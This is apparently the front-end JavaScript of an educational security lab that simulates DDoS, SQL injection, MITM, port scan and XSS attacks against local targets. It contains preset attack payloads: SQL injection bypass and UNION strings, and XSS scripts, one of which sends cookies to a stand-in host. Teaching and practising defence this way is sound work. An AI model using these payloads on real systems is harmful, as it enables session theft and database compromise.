/* CyberShield Lab & Auditor — front-end controller.
 * Vanilla JS, no inline handlers (the page CSP is script-src 'self'): everything is wired by event delegation. */
(() => {
  "use strict";

  /* ================================================================ helpers */
  const $ = (sel, root = document) => root.querySelector(sel);
  const $$ = (sel, root = document) => Array.from(root.querySelectorAll(sel));
  const esc = (v) => String(v ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  const SEVS = ["Critical", "High", "Medium", "Low", "Pass"];
  const LABS = ["ddos", "sqli", "mitm", "portscan", "xss"];
  const VIEWS = ["overview", "lab", "auditor", "toolkit", "reports", "settings"];
  const STORE_KEY = "cybershield.progress.v3";
  const SAMPLE_JWT = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJtb2hhbW1lZCIsIm5hbWUiOiJNb2hhbW1lZCIsInJvbGUiOiJkZW1vIiwiaWF0IjoxNzY3MjI1NjAwLCJleHAiOjE3NjcyMjkyMDB9.4z1P1Q5r5pX8q2w7e9r0t3y6u8i1o4p7a2s5d8f0g3h";

  const state = {
    lang: "en",
    cfg: {},
    health: null,
    view: "overview",
    lab: "ddos",
    defense: { ddos: { main: true }, sqli: { main: true }, mitm: { main: true }, portscan: { main: true }, xss: { encode: false, csp: false } },
    audit: null,
    history: [],
    sevFilter: "all",
    search: "",
    tool: "net",
    netLoaded: false,
    cache: {}, // last tool responses, re-rendered on language switch
    timers: { ddosLog: null, scan: [] },
    ddosHold: 0,
    scanning: false,
    xssRun: null,
    xssView: "src",
    xssLast: { src: "", headers: "" },
    sqliLast: null,
    mitmLast: null,
    portStates: null,
    pwdSeq: 0,
    progress: loadProgress(),
  };

  function loadProgress() {
    try {
      const p = JSON.parse(localStorage.getItem(STORE_KEY) || "{}");
      return { missions: p.missions || {}, quiz: p.quiz || {} };
    } catch {
      return { missions: {}, quiz: {} };
    }
  }
  function saveProgress() {
    try { localStorage.setItem(STORE_KEY, JSON.stringify(state.progress)); } catch { /* private mode */ }
  }

  /* ---------------- i18n */
  function t(key, vars) {
    const dict = window.I18N[state.lang] || window.I18N.en;
    let s = dict[key] ?? window.I18N.en[key] ?? key;
    if (vars) s = s.replace(/\{(\w+)\}/g, (m, k) => (vars[k] ?? m));
    return s;
  }
  const L = (obj) => (obj ? obj[state.lang] ?? obj.en ?? "" : "");
  const pick = (data, base) => (state.lang === "ar" ? data[base + "_ar"] ?? data[base + "_en"] ?? data[base] : data[base + "_en"] ?? data[base]) ?? "";
  const errText = (d) => (d ? (state.lang === "ar" ? d.error_ar || d.error : d.error_en || d.error) : "") || t("toast_network_error");
  const num = (n) => Number(n).toLocaleString(state.lang === "ar" ? "ar-IQ-u-nu-latn" : "en-US");

  /* ---------------- API */
  async function api(path, body) {
    const opts = body === undefined ? {} : { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(body) };
    let res;
    try {
      res = await fetch(path, { ...opts, cache: "no-store", credentials: "same-origin" });
    } catch {
      setEngineOnline(false);
      return { ok: false, error: t("toast_network_error"), error_en: window.I18N.en.toast_network_error, error_ar: window.I18N.ar.toast_network_error };
    }
    let data;
    try { data = await res.json(); } catch { data = { ok: false, error: `HTTP ${res.status}` }; }
    if (!res.ok && data && data.ok === undefined) data.ok = false;
    return data;
  }

  /* ---------------- toasts */
  function toast(msg, kind = "") {
    const box = $("#toasts");
    const el = document.createElement("div");
    el.className = `toast ${kind}`;
    el.textContent = msg;
    box.appendChild(el);
    while (box.children.length > 4) box.firstChild.remove();
    setTimeout(() => { el.classList.add("out"); setTimeout(() => el.remove(), 320); }, kind === "win" ? 4200 : 3200);
  }

  /* ================================================================ language & branding */
  function applyLanguage(lang, persist = true) {
    state.lang = lang === "ar" ? "ar" : "en";
    document.documentElement.lang = state.lang;
    document.documentElement.dir = state.lang === "ar" ? "rtl" : "ltr";
    if (persist) try { localStorage.setItem("cybershield.lang", state.lang); } catch { /* ignore */ }
    $$("[data-i18n]").forEach((el) => { el.textContent = t(el.dataset.i18n); });
    $$("[data-i18n-ph]").forEach((el) => { el.placeholder = t(el.dataset.i18nPh); });
    $$("[data-i18n-aria]").forEach((el) => { el.setAttribute("aria-label", t(el.dataset.i18nAria)); });
    $$("[data-lang]").forEach((b) => b.classList.toggle("active", b.dataset.lang === state.lang));
    window.LabCanvas.setLang(state.lang);
    const tb = $("#themeToggle");
    if (tb) tb.title = t(currentTheme() === "light" ? "theme_dark" : "theme_light");
    renderAll();
  }

  /* ================================================================ theme (Obsidian dark / Executive light) */
  function currentTheme() { return document.documentElement.dataset.theme === "light" ? "light" : "dark"; }
  function applyTheme(theme, persist = true) {
    const th = theme === "light" ? "light" : "dark";
    document.documentElement.dataset.theme = th;
    if (persist) try { localStorage.setItem("cybershield.theme", th); } catch { /* ignore */ }
    const btn = $("#themeToggle");
    if (btn) {
      btn.setAttribute("aria-pressed", th === "light" ? "true" : "false");
      btn.title = t(th === "light" ? "theme_dark" : "theme_light");
    }
    if (window.LabCanvas.setTheme) window.LabCanvas.setTheme(th);
  }

  function renderAll() {
    renderBranding();
    renderEngine();
    renderOverview();
    renderDefenseToggles();
    updateLabUI();
    renderMissions();
    renderQuiz();
    rerenderLabPanels();
    if (state.audit) renderAudit(state.audit, false); else renderAuditEmpty();
    renderHistory();
    rerenderTools();
    renderShortcuts();
  }

  function renderBranding() {
    const c = state.cfg;
    const g = (k) => (state.lang === "ar" ? c[k + "_ar"] : c[k + "_en"]) || c[k + "_en"] || "";
    $("#headerPlatformTitle").textContent = g("platform_name") || "CyberShield Lab & Auditor";
    $("#headerDeptSubtitle").textContent = [g("college"), g("department")].filter(Boolean).join(" · ");
    $("#headerStudentText").textContent = [g("student"), g("stage")].filter(Boolean).join(" · ");
    $("#footerAttribution").textContent = t("footer", { college: g("college"), dept: g("department"), student: g("student"), stage: g("stage") });
    document.title = `${g("platform_name") || "CyberShield"} — ${g("college")}`;
  }

  function setEngineOnline(online) {
    $(".engine-card").classList.toggle("offline", !online);
    $(".engine-row b").textContent = online ? t("system_connected") : t("system_offline");
  }
  function renderEngine() {
    const h = state.health;
    setEngineOnline(!!h);
    if (!h) return;
    const mode = h.windows ? t("engine_mode_real") : t("engine_mode_demo", { os: "Linux/macOS" });
    $("#engineMeta").textContent = t("engine_meta", { version: h.version, mode });
  }

  /* ================================================================ navigation */
  function switchView(name, push = true) {
    if (!VIEWS.includes(name)) name = "overview";
    state.view = name;
    $$(".view").forEach((v) => v.classList.toggle("active", v.id === `view-${name}`));
    $$(".nav-item").forEach((n) => n.classList.toggle("active", n.dataset.view === name));
    if (push && location.hash !== `#${name}`) history.replaceState(null, "", `#${name}`);
    window.scrollTo({ top: 0, behavior: "instant" in window ? "instant" : "auto" });
    if (name === "lab") requestAnimationFrame(() => window.LabCanvas.resize());
    if (name === "toolkit" && state.tool === "net" && !state.netLoaded) loadNetSnapshot();
    if (name === "reports") loadHistory();
  }

  /* ================================================================ overview */
  function renderOverview() {
    const p = state.progress;
    let missionsDone = 0, missionsTotal = 0, quizCorrect = 0, quizTotal = 0;
    const rows = LABS.map((lab) => {
      const ms = window.MISSIONS[lab];
      const md = ms.filter((m) => p.missions[m.id]).length;
      const qz = p.quiz[lab] || { answers: [] };
      const qc = (qz.answers || []).filter((a) => a === true).length;
      const qt = window.QUIZ_BANK[lab].length;
      missionsDone += md; missionsTotal += ms.length; quizCorrect += qc; quizTotal += qt;
      const pct = Math.round(((md + qc) / (ms.length + qt)) * 100);
      return `<div class="prog-row"><span>${esc(L(window.LAB_META[lab].name))}</span><div class="prog-track"><i style="width:${pct}%"></i></div><b>${pct}%</b></div>`;
    });
    $("#ovClassProgress").innerHTML = rows.join("");
    $("#ovClassChip").textContent = t("ov_class_chip", { done: missionsDone, total: missionsTotal });
    $("#overviewQuizScore").textContent = `${Math.round((quizCorrect / quizTotal) * 100)}%`;
    const last = state.history[0] || state.audit;
    $("#overviewLastScore").textContent = last ? last.score : "--";
    const h = state.health;
    const kv = [
      [t("kv_engine"), h ? h.engine : "—"],
      [t("kv_host_mode"), h ? (h.windows ? t("mode_real") : t("mode_demo")) : "—"],
      [t("kv_python"), h ? `Python ${h.python}` : "—"],
      [t("kv_bind"), h ? `http://${h.bind || "127.0.0.1:8765"}` : "—", true],
      [t("kv_last_audit"), last ? `${last.timestamp} · ${last.score}/100` : t("kv_none"), true],
    ];
    $("#ovPlatformKv").innerHTML = kv.map(([k, v, m]) => `<span class="k">${esc(k)}</span><span class="v${m ? " mono" : ""}">${esc(v)}</span>`).join("");
    $("#navReportsCount").textContent = state.history.length;
  }

  /* ================================================================ labs */
  const VIRTUAL_PORTS = [
    { port: 21, svc: "FTP", risky: true, banner: "220 (vsFTPd 2.3.4)" },
    { port: 22, svc: "SSH", risky: false, banner: "SSH-2.0-OpenSSH_7.2p2 Ubuntu" },
    { port: 23, svc: "Telnet", risky: true, banner: "Ubuntu 16.04 LTS login:" },
    { port: 80, svc: "HTTP", risky: true, banner: "Server: Apache/2.4.29 (Ubuntu)" },
    { port: 443, svc: "HTTPS", risky: false, banner: "nginx · TLS 1.3" },
    { port: 445, svc: "SMB", risky: true, banner: "Samba 3.0.20-Debian" },
    { port: 3306, svc: "MySQL", risky: true, banner: "5.5.62-0ubuntu0.14.04.1" },
    { port: 3389, svc: "RDP", risky: true, banner: "xrdp 0.9.1 (no NLA)" },
  ];
  const SQLI_PRESETS = {
    bypass: ["' OR '1'='1' --", "anything"],
    admin: ["admin' --", "x"],
    union: ["' UNION SELECT id, username, full_name, role, password FROM users --", "x"],
    error: ["admin'", "x"],
    valid: ["mohammed", "LabUser#301"],
  };
  const XSS_PRESETS = {
    alert: "<script>alert('XSS by CyberShield Lab')</script>",
    cookie: "<script>new Image().src='https://evil.example/steal?c='+encodeURIComponent(document.cookie)</script>",
    img: "<img src=x onerror=\"alert('img onerror fired')\">",
    svg: "<svg onload=\"alert('svg onload fired')\"></svg>",
    deface: "<h2 style=\"color:#c00\">Library hacked!</h2><script>document.body.style.background='#ffe4e4';alert('defaced')</script>",
    benign: "network security",
  };

  const anyDefense = (lab = state.lab) => Object.values(state.defense[lab]).some(Boolean);
  const allDefense = (lab = state.lab) => Object.values(state.defense[lab]).every(Boolean);

  function addLog(type, text) {
    const box = $("#labEventLog");
    const el = document.createElement("div");
    el.className = `log-line ${type}`;
    const tag = { alert: "ALERT", blocked: "BLOCK", allow: "ALLOW", info: "INFO", win: "GOAL" }[type] || "INFO";
    const now = new Date();
    el.innerHTML = `<time>${now.toTimeString().slice(0, 8)}</time><span class="tag">${tag}</span><span></span>`;
    el.lastChild.textContent = text;
    box.prepend(el);
    while (box.children.length > 120) box.lastChild.remove();
  }

  function stopLabLoops() {
    if (state.timers.ddosLog) { clearInterval(state.timers.ddosLog); state.timers.ddosLog = null; }
    state.timers.scan.forEach(clearTimeout);
    state.timers.scan = [];
    state.scanning = false;
  }

  function selectLab(lab, log = true) {
    if (!LABS.includes(lab)) lab = "ddos";
    stopLabLoops();
    state.lab = lab;
    state.ddosHold = 0;
    window.LabCanvas.setLab(lab);
    window.LabCanvas.setDefense(state.defense[lab]);
    $$("#labTabs .tab").forEach((tb) => { tb.classList.toggle("active", tb.dataset.lab === lab); tb.setAttribute("aria-selected", tb.dataset.lab === lab); });
    $$(".lab-panel").forEach((p) => p.classList.toggle("hidden", p.dataset.panel !== lab));
    renderDefenseToggles();
    updateLabUI();
    renderMissions();
    renderQuiz();
    rerenderLabPanels();
    if (lab === "xss" && !$("#xssFrame").getAttribute("src")) runXss(true);
    if (log) addLog("info", t("log_loaded", { lab: L(window.LAB_META[lab].name), mode: anyDefense(lab) ? t("log_mode_def") : t("log_mode_vuln") }));
    requestAnimationFrame(() => window.LabCanvas.resize());
  }

  function renderDefenseToggles() {
    const meta = window.LAB_META[state.lab];
    $("#defenseToggles").innerHTML = meta.defenses.map((d) => {
      const on = !!state.defense[state.lab][d.id];
      return `<div class="def-row ${on ? "on" : "off"}">
        <div><b>${esc(L(d.name))}</b><small>${esc(L(d.sub))}</small></div>
        <label class="switch" aria-label="${esc(L(d.name))}"><input type="checkbox" data-def="${d.id}" ${on ? "checked" : ""}/><span class="track"></span></label>
      </div>`;
    }).join("");
  }

  function updateLabUI() {
    const lab = state.lab;
    const meta = window.LAB_META[lab];
    const def = state.defense[lab];
    $("#topoLabName").textContent = `· ${L(meta.name)}`;
    $("#labTargetMeta").textContent = L(meta.target);
    $("#labConceptText").textContent = L(meta.concept);
    // pills
    let pills;
    if (meta.defenses.length > 1) pills = meta.defenses.map((d, i) => (def[d.id] ? meta.pills_on[i] : meta.pills_off[i]));
    else pills = def.main ? meta.pills_on : meta.pills_off;
    $("#defensePills").innerHTML = pills.map((p) => `<span class="pill-box">${esc(L(p.k))}: <b class="${p.c}" dir="ltr">${esc(p.v)}</b></span>`).join("");
    // action button
    const btn = $("#btnLaunchAttack");
    const attacking = window.LabCanvas.isAttacking();
    const label = {
      ddos: attacking ? t("btn_stop_attack") : t("btn_launch_attack"),
      sqli: t("btn_exec_sqli"),
      mitm: t("btn_send_mitm"),
      portscan: state.scanning ? t("btn_scanning_lab") : t("btn_start_scan"),
      xss: t("btn_exec_xss"),
    }[lab];
    $("#btnLaunchAttackText").textContent = label;
    btn.classList.toggle("running", lab === "ddos" && attacking);
    btn.disabled = lab === "portscan" && state.scanning;
    // badge
    const badge = $("#topologyStatusBadge");
    const ddosLive = lab === "ddos" && attacking;
    const scanLive = lab === "portscan" && state.scanning;
    if (ddosLive || scanLive) { badge.className = "live-badge attack"; badge.textContent = t("badge_attack"); }
    else if (allDefense(lab)) { badge.className = "live-badge ok"; badge.textContent = t("badge_protected"); }
    else if (anyDefense(lab)) { badge.className = "live-badge warn"; badge.textContent = t("badge_partial"); }
    else { badge.className = "live-badge bad"; badge.textContent = t("badge_vulnerable"); }
    // chips
    const mchip = $("#mitmProtocolChip");
    mchip.textContent = state.defense.mitm.main ? t("mitm_chip_on") : t("mitm_chip_off");
    mchip.className = `chip ${state.defense.mitm.main ? "c-green" : "c-red"}`;
    const ids = $("#idsBanChip");
    if (window.LabCanvas.getStats().banned && lab === "portscan") { ids.textContent = t("ids_banned"); ids.className = "chip c-violet"; }
    else { ids.textContent = state.defense.portscan.main ? t("ids_watching") : t("ids_offline"); ids.className = `chip ${state.defense.portscan.main ? "c-cyan" : "c-red"}`; }
    updateSqlPreview();
    updateHud(window.LabCanvas.getStats());
  }

  function updateHud(s) {
    const hud = $("#topoHud");
    let items = [];
    if (state.lab === "ddos") items = [`SLA ${s.sla.toFixed(1)}%`, `${s.inbound.toFixed(1)} Gbps`];
    else if (state.lab === "xss") items = [`encode=${state.defense.xss.encode ? "on" : "off"}`, `csp=${state.defense.xss.csp ? "on" : "off"}`];
    else items = [anyDefense() ? t("badge_protected") : t("badge_vulnerable")];
    hud.innerHTML = items.map((i) => `<span dir="ltr">${esc(i)}</span>`).join("");
  }

  function onStats(s) {
    if (state.lab !== "ddos") return;
    const sla = $("#mSla");
    sla.textContent = `${s.sla.toFixed(1)}%`;
    sla.className = s.sla >= 95 ? "ok" : s.sla >= 70 ? "warn" : "bad";
    const bl = $("#mBacklog");
    bl.textContent = `${Math.round(s.backlog)}%`;
    bl.className = s.backlog < 40 ? "ok" : s.backlog < 80 ? "warn" : "bad";
    $("#mInbound").textContent = `${s.inbound.toFixed(1)} Gbps`;
    $("#mDropped").textContent = num(s.dropped);
    updateHud(s);
    // mission checks (called every ~0.2 s)
    if (s.attacking && state.defense.ddos.main && s.sla > 95) {
      state.ddosHold += 0.2;
      if (state.ddosHold >= 10) completeMission("ddos_hold");
    } else state.ddosHold = 0;
    if (s.attacking && !state.defense.ddos.main && s.sla < 60) completeMission("ddos_fall");
  }

  async function labAction() {
    switch (state.lab) {
      case "ddos": return toggleDdos();
      case "sqli": return runSqli();
      case "mitm": return runMitm();
      case "portscan": return runPortScanLab();
      case "xss": return runXss();
    }
  }

  /* ---------------- DDoS */
  function toggleDdos() {
    const next = !window.LabCanvas.isAttacking();
    window.LabCanvas.setAttacking(next);
    stopLabLoops();
    state.ddosHold = 0;
    if (next) {
      addLog("alert", t("log_ddos_start"));
      const bots = ["45.134.26.9", "185.220.101.4", "103.42.91.18", "91.240.118.7", "193.42.33.12", "5.188.10.144"];
      state.timers.ddosLog = setInterval(() => {
        const ip = bots[Math.floor(Math.random() * bots.length)];
        const s = window.LabCanvas.getStats();
        if (state.defense.ddos.main) {
          addLog("blocked", t("log_ddos_block", { ip }));
          if (Math.random() < 0.45) addLog("allow", t("log_ddos_allow", { n: 10 + Math.floor(Math.random() * 90) }));
        } else addLog("alert", t("log_ddos_crit", { ip, pct: Math.round(s.backlog) }));
      }, 950);
    } else addLog("info", t("log_ddos_stop"));
    updateLabUI();
  }

  /* ---------------- SQLi */
  function sqlHighlight(sql) {
    return esc(sql)
      .replace(/(--[^\n]*)/g, '<span class="tk-cm">$1</span>')
      .replace(/\b(SELECT|FROM|WHERE|AND|OR|UNION|ORDER BY|LIMIT)\b/g, '<span class="tk-kw">$1</span>');
  }
  function updateSqlPreview() {
    if (state.lab !== "sqli" || state.sqliLast) return;
    const u = $("#sqliUsername").value, p = $("#sqliPassword").value;
    const box = $("#sqliExecutedSql");
    if (state.defense.sqli.main) {
      box.innerHTML = `${sqlHighlight("SELECT id, username, full_name, role, department FROM users WHERE username = ? AND password = ?")}\n<span class="tk-cm">${esc(t("sqli_bound", { params: JSON.stringify([u, "***"]) }))}</span>`;
    } else {
      box.innerHTML = `${sqlHighlight("SELECT id, username, full_name, role, password FROM users WHERE username = '")}<span class="tk-bad">${esc(u)}</span>' <span class="tk-kw">AND</span> password = '<span class="tk-bad">${esc(p)}</span>'`;
    }
  }

  async function runSqli() {
    const username = $("#sqliUsername").value;
    const password = $("#sqliPassword").value;
    const btn = $("#btnLaunchAttack");
    btn.disabled = true;
    const data = await api("/api/lab/sqli", { username, password, defense_enabled: state.defense.sqli.main });
    btn.disabled = false;
    if (!data || !data.status) { toast(errText(data), "bad"); return; }
    state.sqliLast = data;
    renderSqliResult();
    const rows = data.rows_returned || [];
    if (data.status === "compromised") {
      window.LabCanvas.burst("breach");
      addLog("alert", t("log_sqli_breach", { n: rows.length }));
      if (rows.some((r) => r.username === "admin")) completeMission("sqli_admin");
      if (rows.length >= 5 && /union/i.test(username + password)) completeMission("sqli_union");
    } else if (data.status === "blocked_by_waf") {
      window.LabCanvas.burst("attack-blocked");
      addLog("blocked", t("log_sqli_waf", { reason: pick(data, "waf_reason") }));
    } else if (data.status === "sql_error") {
      window.LabCanvas.burst("breach");
      addLog("alert", t("log_sqli_error", { msg: data.sql_error || "" }));
    } else {
      window.LabCanvas.burst("safe");
      if (data.authenticated) addLog("allow", t("log_sqli_ok", { user: rows[0] ? rows[0].username : username }));
      else addLog(state.defense.sqli.main ? "allow" : "info", state.defense.sqli.main ? t("log_sqli_safe", { status: data.status }) : t("log_sqli_denied"));
    }
  }

  function renderSqliResult() {
    const data = state.sqliLast;
    if (!data) { updateSqlPreview(); return; }
    const box = $("#sqliExecutedSql");
    box.innerHTML = sqlHighlight(data.executed_sql) + (data.bound_params ? `\n<span class="tk-cm">${esc(t("sqli_bound", { params: JSON.stringify(data.bound_params) }))}</span>` : "");
    const bad = data.status === "compromised" || data.status === "sql_error";
    const banner = $("#sqliResultBanner");
    banner.textContent = pick(data, "message");
    banner.className = `banner ${bad ? "danger" : data.status === "blocked_by_waf" ? "info" : "ok"}`;
    const rows = data.rows_returned || [];
    $("#sqliTableWrap").classList.toggle("hidden", !rows.length);
    $("#sqliResultBody").innerHTML = rows.map((r) => `<tr>
      <td class="mono">${esc(r.id)}</td><td class="mono"><b>${esc(r.username)}</b></td><td>${esc(r.full_name)}</td><td>${esc(r.role)}</td>
      <td class="mono ${r.password ? "c-red" : "c-green"}">${esc(r.password || t("sqli_hidden"))}</td></tr>`).join("");
  }

  /* ---------------- MITM */
  function renderArpTable(poisoned) {
    const rows = [
      ["192.168.10.1", poisoned ? "AA-BB-CC-DE-AD-01" : "00-1A-2B-3C-4D-5E", poisoned],
      ["192.168.10.66", "AA-BB-CC-DE-AD-01", false],
      ["192.168.10.40", "3C-52-82-19-AF-07", false],
    ];
    $("#mitmArpBody").innerHTML = rows.map(([ip, mac, bad], i) => `<tr class="${bad ? "row-flag" : ""}">
      <td class="mono">${ip}${i === 0 ? ` <span class="muted small">(${esc(t("arp_gateway"))})</span>` : i === 1 ? ` <span class="muted small">(${esc(t("arp_attacker"))})</span>` : ""}</td>
      <td class="mono">${mac}</td>
      <td>${bad ? `<span class="sev sev-Critical">${esc(t("arp_poisoned"))}</span>` : `<span class="sev sev-Pass">${esc(t("arp_ok"))}</span>`}</td></tr>`).join("");
  }

  function runMitm() {
    const user = $("#mitmUser").value || "user@cybershield.local";
    const pass = $("#mitmPass").value || "Secret123";
    const defended = state.defense.mitm.main;
    window.LabCanvas.burst(defended ? "safe" : "leak");
    const cipher = Array.from({ length: 64 }, () => Math.floor(Math.random() * 256).toString(16).padStart(2, "0").toUpperCase()).join(" ");
    state.mitmLast = { defended, user, pass, cipher };
    renderMitm();
    if (defended) { addLog("blocked", t("log_mitm_safe")); completeMission("mitm_defend"); }
    else { addLog("alert", t("log_mitm_leak", { user })); completeMission("mitm_capture"); }
  }

  function renderMitm() {
    const m = state.mitmLast;
    renderArpTable(!!(m && !m.defended));
    const box = $("#mitmCapturedBox");
    if (!m) { box.textContent = t("mitm_idle"); return; }
    if (!m.defended) {
      box.innerHTML = `<span class="tk-bad">[ARP] 192.168.10.1 is-at AA:BB:CC:DE:AD:01 (attacker)</span>
<span class="tk-dim">[HTTP] 192.168.10.25:51734 → 10.10.20.10:80  (cleartext)</span>
<span class="tk-kw">POST</span> /portal/login HTTP/1.1
Host: portal.cybershield.local
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=8f2a91c04e7d

username=<span class="tk-bad">${esc(encodeURIComponent(m.user))}</span>&amp;password=<span class="tk-bad">${esc(encodeURIComponent(m.pass))}</span>`;
    } else {
      box.innerHTML = `<span class="tk-ok">[DAI] dropped forged ARP reply from AA:BB:CC:DE:AD:01 on Gi0/14 (no DHCP binding)</span>
<span class="tk-ok">[TLS] TLSv1.3 · TLS_AES_256_GCM_SHA384 · cert CN=portal.cybershield.local ✓</span>
<span class="tk-dim">[CAPTURE] 17 03 03 00 9c  application_data (encrypted)</span>
${m.cipher}

<span class="tk-ok">→ 0 bytes of plaintext credentials exposed.</span>`;
    }
  }

  /* ---------------- Port scan (simulated lab) */
  function renderPortMatrix() {
    const st = state.portStates || {};
    const label = { OPEN_RISK: ["port_open_risk", "sev-Critical", "open-risk"], OPEN_SAFE: ["port_open_safe", "sev-Pass", "open-safe"], FILTERED: ["port_filtered", "sev-Low", "filtered"], BANNED: ["port_banned", "sev-Info", "banned"], PROBING: ["btn_scanning_lab", "sev-Medium", "probing"] };
    $("#portGrid").innerHTML = VIRTUAL_PORTS.map((p) => {
      const s = st[p.port];
      const [key, sevCls, tileCls] = label[s] || ["port_idle", "", ""];
      const showBanner = s === "OPEN_RISK" || s === "OPEN_SAFE";
      return `<div class="port-tile ${tileCls}"><div class="pt-head"><strong>:${p.port} ${p.svc}</strong><span class="sev ${sevCls || "chip"}">${esc(t(key))}</span></div>
        <span class="pt-banner">${showBanner ? esc(p.banner) : esc(t("port_no_banner"))}</span></div>`;
    }).join("");
  }

  function runPortScanLab() {
    if (state.scanning) return;
    stopLabLoops();
    state.scanning = true;
    window.LabCanvas.setIdsBanned(false);
    state.portStates = {};
    renderPortMatrix();
    const defended = state.defense.portscan.main;
    addLog("alert", t("log_scan_start"));
    let banned = false;
    VIRTUAL_PORTS.forEach((item, idx) => {
      state.timers.scan.push(setTimeout(() => {
        state.portStates[item.port] = "PROBING";
        renderPortMatrix();
      }, idx * 380 + 40));
      state.timers.scan.push(setTimeout(() => {
        let res;
        if (defended) {
          if (idx >= 4) {
            res = "BANNED";
            window.LabCanvas.burst("probe", "ban");
            if (!banned) {
              banned = true;
              window.LabCanvas.setIdsBanned(true);
              window.LabCanvas.burst("ban");
              addLog("blocked", t("log_scan_ban"));
              completeMission("scan_ban");
            }
          } else if (item.port === 443) {
            res = "OPEN_SAFE";
            window.LabCanvas.burst("probe", "open");
            addLog("allow", t("log_scan_allow"));
          } else {
            res = "FILTERED";
            window.LabCanvas.burst("probe", "drop");
            addLog("blocked", t("log_scan_drop", { port: item.port, svc: item.svc }));
          }
        } else {
          res = item.risky ? "OPEN_RISK" : "OPEN_SAFE";
          window.LabCanvas.burst("probe", "open");
          addLog(item.risky ? "alert" : "info", t("log_scan_open", { port: item.port, svc: item.svc, banner: item.banner }));
        }
        state.portStates[item.port] = res;
        renderPortMatrix();
        if (idx === VIRTUAL_PORTS.length - 1) {
          state.scanning = false;
          const vals = Object.values(state.portStates);
          addLog("info", t("log_scan_done", { open: vals.filter((v) => v.startsWith("OPEN")).length, filtered: vals.filter((v) => v === "FILTERED" || v === "BANNED").length }));
          if (!defended) completeMission("scan_expose");
          updateLabUI();
        } else updateLabUI();
      }, (idx + 1) * 380));
    });
    updateLabUI();
  }

  /* ---------------- XSS (real reflected page in a sandboxed iframe) */
  function xssUrl(q) {
    const d = state.defense.xss;
    return `/lab/xss/search?q=${encodeURIComponent(q)}&enc=${d.encode ? 1 : 0}&csp=${d.csp ? 1 : 0}`;
  }

  async function runXss(silent = false) {
    const q = $("#xssPayload").value;
    const d = { ...state.defense.xss };
    const url = xssUrl(silent ? "" : q);
    const run = { id: Date.now(), q: silent ? "" : q, def: d, events: [], loaded: false, silent };
    state.xssRun = run;
    const bar = $("#xssUrlBar");
    bar.innerHTML = `library.cybershield.local/search?q=<span class="bad">${esc(encodeURIComponent(run.q))}</span>`;
    if (!silent) {
      window.LabCanvas.burst("link");
      setTimeout(() => window.LabCanvas.burst("request", !d.encode && /[<>]/.test(q)), 450);
      addLog("info", t("log_xss_request", { q: run.q.length > 70 ? run.q.slice(0, 70) + "…" : run.q, enc: d.encode ? t("on") : t("off"), csp: d.csp ? t("on") : t("off") }));
      const banner = $("#xssResultBanner");
      banner.className = "banner neutral";
      banner.textContent = t("xss_loading");
    }
    $("#xssFrame").src = url;
    // Fetch the same URL separately to show the raw response (a new nonce, same content).
    try {
      const res = await fetch(url, { cache: "no-store" });
      const body = await res.text();
      const hdrs = [];
      res.headers.forEach((v, k) => hdrs.push([k, v]));
      hdrs.sort((a, b) => a[0].localeCompare(b[0]));
      state.xssLast = { src: body, headers: `HTTP/1.1 ${res.status} ${res.statusText}\n` + hdrs.map(([k, v]) => `${k}: ${v}`).join("\n"), q: run.q, encoded: d.encode };
      renderXssSource();
    } catch { /* source view is optional */ }
  }

  function renderXssSource() {
    const box = $("#xssSource");
    const last = state.xssLast;
    $$("[data-xss-view]").forEach((b) => b.classList.toggle("active", b.dataset.xssView === state.xssView));
    if (state.xssView === "hdr") {
      box.innerHTML = esc(last.headers || "").replace(/^(content-security-policy|x-cybershield-lab|x-frame-options)(:.*)$/gim, '<span class="tk-ok">$1$2</span>');
      return;
    }
    let html = esc(last.src || "");
    if (last.q && /[<>"']/.test(last.q)) {
      const needle = esc(last.encoded ? escHtmlPy(last.q) : last.q);
      if (needle) html = html.split(needle).join(`<span class="${last.encoded ? "tk-ok" : "tk-bad"}">${needle}</span>`);
    }
    box.innerHTML = html;
    const mark = box.querySelector(".tk-bad, .tk-ok");
    if (mark) box.scrollTop = Math.max(0, mark.offsetTop - 60);
  }
  // mirrors Python's html.escape(quote=True)
  const escHtmlPy = (s) => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#x27;");

  function onXssMessage(e) {
    const frame = $("#xssFrame");
    if (!frame || e.source !== frame.contentWindow) return; // only our sandboxed victim page
    const msg = e.data;
    if (!msg || msg.cs !== "xss-lab" || typeof msg.kind !== "string") return;
    const run = state.xssRun;
    if (!run || run.silent) return;
    const detail = String(msg.detail ?? "").slice(0, 200);
    run.events.push(msg.kind);
    switch (msg.kind) {
      case "alert": addLog("alert", t("log_xss_alert", { detail })); window.LabCanvas.burst("exec"); break;
      case "cookie-read": addLog("alert", t("log_xss_cookie", { detail })); break;
      case "exfil": addLog("alert", t("log_xss_exfil", { detail })); window.LabCanvas.burst("exfil"); break;
      case "csp-block": addLog("blocked", t("log_xss_csp", { detail })); window.LabCanvas.burst("blocked"); break;
      case "js-error": addLog("info", t("log_xss_jserr", { detail })); break;
      case "loaded":
        if (!run.loaded) { run.loaded = true; setTimeout(() => finishXss(run), 700); }
        break;
    }
  }

  function finishXss(run) {
    if (state.xssRun !== run) return;
    const ev = run.events;
    const executed = ev.filter((k) => k === "alert" || k === "cookie-read" || k === "exfil").length;
    const blocked = ev.filter((k) => k === "csp-block").length;
    const hasMarkup = /[<>]/.test(run.q);
    let kind, text;
    if (executed) { kind = "danger"; text = t("xss_res_exec", { n: executed }); }
    else if (blocked) { kind = "ok"; text = t("xss_res_csp", { n: blocked }); }
    else if (hasMarkup && run.def.encode) { kind = "ok"; text = t("xss_res_encoded"); addLog("allow", t("log_xss_inert")); }
    else if (hasMarkup) { kind = "warn"; text = t("log_xss_inert"); }
    else { kind = "neutral"; text = t("xss_res_benign"); }
    run.result = { kind, executed, blocked, hasMarkup };
    renderXssBanner();
    if (executed && !run.def.encode && !run.def.csp && ev.includes("alert")) completeMission("xss_exec");
    if (blocked && !executed && !run.def.encode && run.def.csp) completeMission("xss_csp");
  }

  function renderXssBanner() {
    const run = state.xssRun;
    const banner = $("#xssResultBanner");
